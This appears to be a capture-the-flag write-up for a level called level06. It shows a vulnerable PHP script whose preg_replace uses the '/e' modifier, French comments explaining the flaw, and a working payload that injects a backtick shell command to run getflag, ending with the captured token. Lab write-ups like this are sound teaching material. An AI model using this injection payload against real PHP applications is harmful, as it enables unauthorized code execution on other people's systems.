$ ls -la
-rwsr-x---+ 1 flag06  level06 7503 Aug 30  2015 level06
-rwxr-x---  1 flag06  level06  356 Mar  5  2016 level06.php

$ ./level06
PHP Warning:  file_get_contents(): Filename cannot be empty in /home/user/level06/level06.php on line 4
(binary exec php script. it gives it an arg)

$ ./level06 coucou
PHP Warning:  file_get_contents(coucou): failed to open stream: No such file or directory in /home/user/level06/level06.php on line 4
(takes a file as argument)

***

<?php
function y($m) {
	$m = preg_replace("/\./", " x ", $m);
	$m = preg_replace("/@/", " y", $m);
	return $m;
}
function x($y, $z) {
	// Lit un fichier et met le contenu dans une chaine
	$a = file_get_contents($y);
	// remplace des patterns par d'autre via des REGEX
	// le modifier "e" est la faille. il execute l'arg subsitution avec la fonction eval() qui execute une chaine comme un script php
	// http://www.murraypicton.com/archive/using-phps-preg_replace-with-the-e-modifier.php
	// si on construit une string compatible avec le pattern "/(\[x (.*)\])/e" il va l'executer
	// il execute "y(\"\\2\")" et utilise le resultat pour remplacer
	$a = preg_replace("/(\[x (.*)\])/e", "y(\"\\2\")", $a);
	$a = preg_replace("/\[/", "(", $a);
	$a = preg_replace("/\]/", ")", $a);
	return $a;
}
$r = x($argv[1], $argv[2]);
// affiche la chaine transformée
print $r;
?>

***

The php script use the deprecated and vulnerable regex 'e' modifier So the /(\[x (.*)\])/e regex will evaluate any string arranged in the form "[x (.)]", interpret it as PHP code and call the 'y' function with "." as parameter.

-> getflag:
$ echo '[x ${`getflag`}]' > /tmp/getflag
$ ./level06 /tmp/getflag
PHP Notice:  Undefined variable: Check flag.Here is your token : wiok45aaoguiboiki2tuin6ub
 in /home/user/level06/level06.php(4) : regexp code on line 1
